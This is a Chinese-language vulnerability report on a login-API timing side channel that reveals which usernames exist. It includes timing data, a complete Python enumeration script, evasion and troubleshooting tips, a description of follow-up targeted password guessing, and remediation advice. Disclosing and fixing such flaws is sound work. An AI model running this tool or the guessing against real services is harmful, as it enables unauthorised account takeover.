# 登录接口用户名时序侧信道（bcrypt 分支差分）→ 账号枚举

## 1. 现象
`POST https://<TARGET>/api/v1/auth/login`

请求（存在与不存在的用户名，请求逐字相同，仅换 username）：

```http
POST /api/v1/auth/login HTTP/1.1
Host: <TARGET>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Content-Type: application/json
Accept: application/json
X-Console-Request: browser-v2

{"username":"admin","password":"WrongPass!x%09","totpCode":"","capToken":""}
```

响应（两种情况完全一致，**没有任何文案/状态码/长度差异**）：

```http
HTTP/1.1 401
{"code":40111,"message":"invalid credentials","data":null}
```

差异只在耗时：用户存在时服务端执行 bcrypt（cost≈10，约 60–80ms），不存在时在进入口令校验前就返回。

## 2. 实测数据（30 次/用户名，随机交错，连接复用，间隔 80ms，已丢弃预热）

| username | median | p25 | p75 | n |
|---|---|---|---|---|
| admin | 103.8 | 99.8 | 109.9 | 30 |
| administrator | 102.4 | 100.6 | 108.2 | 30 |
| support | 27.4 | 26.3 | 43.3 | 30 |
| ops | 29.3 | — | — | 30 |
| delivery | 34.1 | — | — | 30 |
| finance | 29.7 | — | — | 30 |
| worker | 30.0 | — | — | 30 |
| qa | 29.3 | — | — | 30 |
| dev | 31.1 | — | — | 30 |
| manager | 31.0 | — | — | 30 |
| nanahae | 30.2 | — | — | 30 |
| root | 31.7 | — | — | 30 |
| zzz_no_such_user_9137（阴性基线） | 28.1 | 27.0 | 38.3 | 30 |

- 存在组最小 ~97ms，不存在组最大 ~54ms，**两组分布完全不重叠**；中位差 ~75ms。
- 全部响应均为 `HTTP 401 {"code":40111,"message":"invalid credentials","data":null}`。
- 扩展候选集到 131 个（站点特征词 / 中文姓氏 / 常见英文名）后仍未发现第三个有效账号 → 全站仅 `admin`、`administrator`。
- 该接口无验证码、无速率限制、无锁定：累计 4000+ 次 401 仍正常响应。

## 3. 判据 / 证伪条件
成立需同时满足：
1. 响应体、状态码逐字一致（排除文案差分型 oracle）；
2. 存在组 p25 **大于** 不存在组 p75（零重叠）；
3. 中位数差 ≥50ms；
4. 阴性基线（随机不存在名）稳定在低位，两轮结论一致。

证伪：若已存在用户名与随机不存在名各 30 次采样中位数差 <15ms，或两组分布重叠 → 本结论不成立。

## 4. 探测器脚本

```python
# -*- coding: utf-8 -*-
"""登录接口用户名存在性时序侧信道探测器（bcrypt 分支差分）

用法:
  python login_timing_user_enum.py https://TARGET/api/v1/auth/login admin,administrator,support,zzz_no_such_user_9137 30
  EXTRA_HEADERS='{"X-Console-Request":"browser-v2","Origin":"https://TARGET"}'   # 额外请求头
  BODY_EXTRA='{"totpCode":"","capToken":""}'                                     # 附加 body 字段
"""
import time, json, sys, os, statistics, random
import requests
requests.packages.urllib3.disable_warnings()

URL = sys.argv[1] if len(sys.argv) > 1 else "https://TARGET/api/v1/auth/login"
USERS = (sys.argv[2] if len(sys.argv) > 2 else
         "admin,administrator,support,ops,delivery,finance,worker,qa,dev,manager,root,zzz_no_such_user_9137").split(",")
N = int(sys.argv[3]) if len(sys.argv) > 3 else 30

PW = os.environ.get("PROBE_PW", "WrongPass!x%09")     # 固定错误口令，绝不能是有效口令
EXTRA_HEADERS = json.loads(os.environ.get("EXTRA_HEADERS", "{}"))
BODY_EXTRA = json.loads(os.environ.get("BODY_EXTRA", "{}"))
INTERVAL = float(os.environ.get("INTERVAL", "0.08"))

S = requests.Session()
S.trust_env = False        # 关键：绕开本机代理/TUN
S.verify = False
S.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Content-Type": "application/json",
    "Accept": "application/json",
})
S.headers.update(EXTRA_HEADERS)


def one(user):
    body = {"username": user, "password": PW}
    body.update(BODY_EXTRA)
    t0 = time.perf_counter()
    try:
        r = S.post(URL, data=json.dumps(body), timeout=15)
        dt = (time.perf_counter() - t0) * 1000
        return dt, r.status_code, r.text[:160]
    except Exception as e:
        dt = (time.perf_counter() - t0) * 1000
        return dt, -1, repr(e)[:160]


def robust(samples):
    s = sorted(samples)
    n = len(s)
    cut = s[:max(3, int(n * 0.9))] if n >= 10 else s    # 丢最慢 10% 网络离群点
    return {"median": round(statistics.median(s), 1),
            "median_trim": round(statistics.median(cut), 1),
            "mean_trim": round(statistics.mean(cut), 1),
            "p25": round(s[n // 4], 1), "p75": round(s[(3 * n) // 4], 1),
            "min": round(min(s), 1), "n": n,
            "over_1000ms": sum(1 for x in samples if x > 1000)}


if __name__ == "__main__":
    data = {u: [] for u in USERS}
    codes = {u: {} for u in USERS}

    for u in USERS:            # 预热丢弃（建连/DNS/TLS）
        one(u); time.sleep(0.1)

    order = []
    for _ in range(N):
        batch = USERS[:]
        random.shuffle(batch)  # 随机交错，避免时间漂移偏向某组
        order.extend(batch)

    for i, u in enumerate(order):
        dt, sc, txt = one(u)
        data[u].append(dt)
        codes[u][sc] = codes[u].get(sc, 0) + 1
        time.sleep(INTERVAL)
        if (i + 1) % 40 == 0:
            print("progress %d/%d" % (i + 1, len(order)), flush=True)

    res = {}
    for u in USERS:
        r = robust(data[u]); r["codes"] = codes[u]; res[u] = r
        print(json.dumps({u: r}, ensure_ascii=False), flush=True)

    items = sorted(res.items(), key=lambda kv: kv[1]["median"])
    base_name, base = items[0]
    print("\n=== VERDICT (baseline=%s median=%.1fms) ===" % (base_name, base["median"]))
    for name, r in items[1:]:
        delta = r["median"] - base["median"]
        overlap = not (r["p25"] > base["p75"])
        flag = "EXISTS?" if (delta >= 50 and not overlap) else "no-diff"
        print("%-28s median=%6.1fms p25=%6.1f p75=%6.1f delta=%+6.1f overlap=%s -> %s"
              % (name, r["median"], r["p25"], r["p75"], delta, overlap, flag))

    fn = "timing_%d_n%d.json" % (int(time.time()), N)
    with open(fn, "w", encoding="utf-8") as f:
        json.dump({"raw": data, "stats": res}, f, ensure_ascii=False, indent=1)
    print("saved", fn)
```

## 5. 失败排查清单
- 采样次数太少 / 非随机交错 → 噪声大、时间漂移系统性偏向某一组。至少 30 次。
- 每次新建连接 → TLS 握手抖动大于分支差。必须 Session 复用连接。
- 走本机 HTTP 代理 / TUN → 延迟被放大或改写。`trust_env=False` 或 `--noproxy '*'`。
- 缺必要请求头 / Content-Type 不对 → 后端直接 500/400，量到的是异常路径耗时（本例缺 `X-Console-Request: browser-v2` 会 500）。
- PowerShell 下 `curl.exe --data "{\"username\":...}"` 引号转义会把 body 截成 2 字节 → 后端 500 `{"code":50000}`，误判接口故障；改用单引号 JSON 或 python。
- 目标出现 429/403 或耗时阶梯式上升（WAF 惩罚延时）→ 立即停手，结论作废。

## 6. 后续利用与影响
- 零凭据、约 30–100ms/次、无锁定即可枚举有效账号 → 把盲口令爆破收敛为对已知账号的精确定向攻击。
- 本例据此确认全站仅 `admin` / `administrator` 两个有效账号（`nanahae`、`root`、`operator`、`support` 等角色词均不存在，亦推翻了更早一次 n=10 的旧测量），随后以 312 条站点特征+常见口令字典、0.35s 间隔对两号定向尝试（预算内 6 次，均 401/40111，未命中）。
- 账号命名本身即有情报价值（暴露管理员账号规范，利于撞库/钓鱼名单）。
- 危害等级 low：不直接泄露 PII，但显著提高弱口令成功率。

## 7. 修复建议
- 用户不存在时也执行一次等价 bcrypt（固定 dummy hash），统一两条分支耗时；
- 登录失败统一返回与统一耗时；
- 增加验证码 / 指数退避 / 账号级与 IP 级限速 / 失败锁定与告警；
- 监控同一来源的批量用户名探测（大量不同 username、极低成功率）。